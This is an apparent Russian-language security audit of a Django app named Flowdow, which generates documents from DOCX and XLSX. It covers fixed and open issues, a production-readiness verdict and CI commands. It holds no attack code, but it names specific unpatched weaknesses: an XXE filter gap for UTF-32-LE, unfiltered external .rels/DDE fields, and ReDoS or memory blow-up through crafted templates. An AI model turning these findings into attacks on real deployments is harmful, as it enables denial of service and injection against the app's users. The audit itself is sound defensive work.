- **RCE / SSTI в Jinja2 через DOCX:** `SafeDocxJinjaEnvironment` на базе `ImmutableSandboxedEnvironment` с очищенными `globals` и `tests`, строгим allowlist AST (`Template`, `Output`, `TemplateData`, `Name[load]`, `Const`, 8 безопасных фильтров), запретом `Call`/`Getattr`/`Getitem`, блокировкой dunder/приватных имён и NFKC-гомоглифов, единым разбором body, headers, footers, footnotes и 6 `core_properties`. Оборотные обходы исполнения кода Python не выявлены.
- **RBAC и IDOR/BOLA:** Централизованная проверка ролей `ADMIN`, `MANAGER`, `OPERATOR`, `VIEWER` на уровне views и сервисов; `VIEWER` получает 403 на любые мутации и скачивания; `is_staff=True` на `VIEWER` не обходит RBAC; `OPERATOR` изолирован по владельцу для `DataSource`, `MappingConfig`, `GenerationBatch`, `GeneratedDocument` и cross-source `DataRecord`.
- **Защита `/media/` и скачиваний:** Маршрут `/media/` отключён даже при `DEBUG=True` (404); все скачивания идут через авторизованные views с `as_attachment=True` и `X-Content-Type-Options: nosniff`.
- **CSRF, XSS, Open Redirect:** Выход только через POST+CSRF, включены `SESSION_COOKIE_HTTPONLY`, `CSRF_COOKIE_HTTPONLY`, `X_FRAME_OPTIONS="DENY"`, `get_safe_redirect_url` корректно режет внешние/схемные/обратно-слешевые URL, в шаблонах и JS отсутствуют `|safe`, `mark_safe`, `innerHTML`.
- **Production-защита конфигурации и Air-Gapped фронтенд:** `DEBUG=False` по умолчанию; `validate_production_settings` блокирует слабые `SECRET_KEY`, `*`/`0.0.0.0`, дефолтные пароли БД; Bootstrap 5.3.3 и Bootstrap Icons 1.11.3 размещены локально в `static/vendor/` без внешних CDN; `Gunicorn` + `WhiteNoise` проверены в работе с `DEBUG=False` без сети.
- **Функциональные дефекты и оптимизации:** Исправлены формы в Django Admin (`CustomUserCreationForm`/`CustomUserChangeForm`), выбор строк в мастере (`select_all` vs `record_ids`), кириллические переменные, строгая ошибка при несуществующем листе XLSX, устранены N+1 запросы, внедрена пагинация и потоковый импорт/ZIP.

### 2. Проблемы, устранённые частично
- **Безопасность OOXML (DOCX/XLSX) и XML:** ZIP-бомбы, path traversal и UTF-8/UTF-16 XXE блокируются, но пропущена кодировка UTF-32-LE (`AUD-006`), отсутствует `defusedxml`, используется чёрный список расширений и не фильтруются внешние `.rels` (`attachedTemplate`) / DDE-поля (`AUD-005`).
- **Целостность БД и Storage при сбоях и конкуренции:** Для одиночных ошибок CSV/XLSX и ZIP очистка работает, но утекают файлы при коллизии версий `Template` (`AUD-004`), отсутствуют `select_for_update()` и partial unique constraint для активного шаблона и организации (`AUD-004`), а сбой `bulk_create` оставляет `GenerationBatch` в `PROCESSING` (`AUD-003`).
- **Готовность к будущему SaaS и Django Storage API:** Сквозной процесс работает на in-memory mock Storage без `.path()`, но `build_safe_file_response` сломан для кастомной `location` в `FileSystemStorage` (`AUD-009`), есть лишние сетевые запросы на S3, а на PostgreSQL падает сам тест `test_saas_readiness.py` (`AUD-007`).
- **DoS-устойчивость парсера DOCX:** Ограничены размер архива, глубина XML и AST, но возможен O(N²) ReDoS в `docxtpl.patch_xml()` и экспоненциальный рост строк в `| replace` (`AUD-002`).

### 3. Новые проблемы, появившиеся после рефакторинга
- Падение `tests/test_saas_readiness.py::test_end_to_end_workflow_with_non_filesystem_storage` на PostgreSQL из-за `res.close()` внутри транзакции `@pytest.mark.django_db` (`AUD-007`).
- Повторный вызов `_flush_pending_documents` в `except Exception:` метода `generate_batch()`, маскирующий сбой `bulk_create` и оставляющий пакет навсегда в `PROCESSING` (`AUD-003`).
- Утечка `.docx`-файла в `TemplateService.create_template_version` при `IntegrityError` внутри `Template.objects.create()` из-за присваивания `created_file_ref` после `create()` (`AUD-004`).
- Поломка `build_safe_file_response` при кастомной `location` у `FileSystemStorage` (`AUD-009`).
- Отсутствие `CONN_HEALTH_CHECKS=True` при новом `DB_CONN_MAX_AGE=60` (`AUD-007`).
- Доверие к первому (левому) IP в `X-Forwarded-For` при `USE_X_FORWARDED_PROTO=True` (`AUD-010`).
- Побочное засорение локальной папки `media/` при запуске нового набора тестов из-за отсутствия изоляции `MEDIA_ROOT` в `conftest.py` (`AUD-013`).

### 4. Непроверенные области
- Реальная сборка образа `Dockerfile.prod` и запуск стека `docker-compose.prod.yml` (в среде отсутствуют Docker Engine и Docker Compose).
- Работа с реальным S3/MinIO-хранилищем через `django-storages` (тестировалось только с in-memory заглушкой `_RemoteOnlyMemoryStorage`).
- Работа за реальным TLS reverse proxy (Nginx/Caddy) и корректность `USE_X_FORWARDED_PROTO` / `CSRF_TRUSTED_ORIGINS` в боевой сетевой топологии.
- Нагрузочное тестирование под параллельными 1000-документными генерациями и конкурентными загрузками в Gunicorn.
- Полный цикл резервного копирования и восстановления (`pg_dump`/`pg_restore` + `tar`) на Docker-томах.
- Открытие сгенерированных `.docx` файлов в настольном Microsoft Word / LibreOffice Writer (проверялась только структура через `python-docx` и `zipfile`).

---

## Итоговый Production Readiness Assessment и ответы на ключевые вопросы

**Общая оценка готовности к промышленной эксплуатации:** **Не готов (Conditional / Blocked for untrusted inputs & personal data without fixes)** — архитектура, RBAC и защита от Jinja2-RCE проработаны на высоком уровне, однако дефекты высокой критичности (High) в целостности транзакций/файлов, обработке символов `&`/`<` (`autoescape=False`), ReDoS/`| replace` DoS и отсутствие реальной Docker-проверки требуют устранения перед запуском с реальными ПДн.

### 1. Можно ли безопасно развернуть Flowdow локально для пилотного использования?
**Да, но только с жёсткими ограничениями (контролируемый пилот на тестовых/обезличенных данных):**
- допустимо в изолированной внутренней сети с доверенными сотрудниками, если используется внешний HTTPS reverse proxy (или корректно настроенные HTTP-флаги для закрытой ЛВС по `DEPLOYMENT.md`);
- **обязательно** предварительно выполнить сборку и прогон `docker compose -f docker-compose.prod.yml` на целевом сервере с Docker, проверить бэкапы, а также не допускать в колонтитулах значений со знаками `&`/`<` и пакетов >128 МБ (либо увеличить `/tmp`).

### 2. Какие проблемы блокируют использование реальных документов и персональных данных?
1. **`AUD-001` (`autoescape=False`):** Искажение реальных названий компаний и реквизитов со знаками `&`, `<`, `>` (например, `ООО «Рога & Копыта»`), падение документов с такими данными в колонтитулах и риск XML-инъекции в WordprocessingML.
2. **`AUD-002` (ReDoS и `| replace` DoS):** Авторизованный оператор может повесить воркеры Gunicorn или вызвать OOM одним небольшим DOCX-шаблоном.
3. **`AUD-003` и `AUD-004` (Целостность и утечка файлов ПДн):** Зависание пакетов в `PROCESSING`, гонки активации шаблонов и остающиеся осиротевшие файлы с ПДн в `/app/media` при сбоях `bulk_create`, коллизиях или таймаутах.
4. **`AUD-005` (Внешние `.rels` / `attachedTemplate`):** Возможность внедрения удалённого шаблона/трекинга в генерируемые документы.
5. **`AUD-012` (Неработающий `retention_days`):** Файлы с ПДн никогда автоматически не удаляются с диска, несмотря на настройку срока хранения в UI.
6. **`AUD-008` (Лимит `/tmp` 128 МБ) и отсутствие проверки Docker-стека:** Риск падения крупных реальных пакетов и непроверенный в реальном контейнере prod-деплой.
7. **`AUD-010` и `AUD-007`:** Необходимость настройки `CONN_HEALTH_CHECKS=True`, защиты `UserLoginView` от перебора паролей и корректного доверия заголовку `X-Forwarded-For` для достоверного аудита доступа к ПДн.

### 3. Какие изменения необходимо сделать до создания SaaS-версии?
1. **Изоляция арендаторов (Multi-tenancy):** Добавить `organization_id` (`Tenant` FK) во все доменные модели (`User`, `DocumentType`, `Template`, `DataSource`, `MappingConfig`, `GenerationBatch`, `AuditLog`), заменить глобальные `unique=True` (`DocumentType.name/slug`, `User.username` при необходимости) на составные ограничения в рамках организации, внедрить обязательный tenant-scoping в сервисах/менеджерах.
2. **Асинхронная очередь задач (Celery / Dramatiq / RQ):** Вынести генерацию пакетов, сборку ZIP и тяжёлый импорт XLSX/CSV из синхронных HTTP-воркеров Gunicorn в фоновых воркеров с квотами, таймаутами и восстановлением после сбоев.
3. **Полноценный облачный Storage (S3/GCS) и отказ от общих локальных допущений:** Перевести `build_safe_file_response` на presigned URLs или потоковую отдачу без `MEDIA_ROOT`, убрать лишние round-trips (`exists()` перед `open()`, загрузку невалидных CSV на S3 до парсинга), вынести сборку больших ZIP за пределы 128 МБ `tmpfs`.
4. **Непредсказуемые идентификаторы:** Заменить `<int:pk>` в URL на UUID/ULID или строгие tenant-scoped идентификаторы для дополнительной защиты от перебора.
5. **Самообслуживание, управление пользователями и lifecycle ПДн:** Реализовать внутриприложенческий UI/API управления пользователями и ролями, автоматическое исполнение `retention_days`, brute-force защиту, rate limiting на загрузку/генерацию и CI-прогон на реальном PostgreSQL и объектном хранилище.

---

## Команды для CI-проверки на PostgreSQL

```bash
# 1. Линтинг и форматирование
ruff check .
ruff format --check .

# 2. Проверка отсутствия несозданных миграций и deploy-конфигурации
python manage.py makemigrations --check --dry-run
DEBUG=False SECRET_KEY='replace-with-ci-50-plus-random-chars-here-1234567890' \
  ALLOWED_HOSTS='localhost,127.0.0.1' DB_PASSWORD='ci_pg_password' \
  python manage.py check --deploy

# 3. Полный прогон pytest на PostgreSQL
DB_ENGINE=django.db.backends.postgresql \
DB_NAME=flowdow DB_USER=flowdow DB_PASSWORD=ci_pg_password \
DB_HOST=127.0.0.1 DB_PORT=5432 \
pytest
```
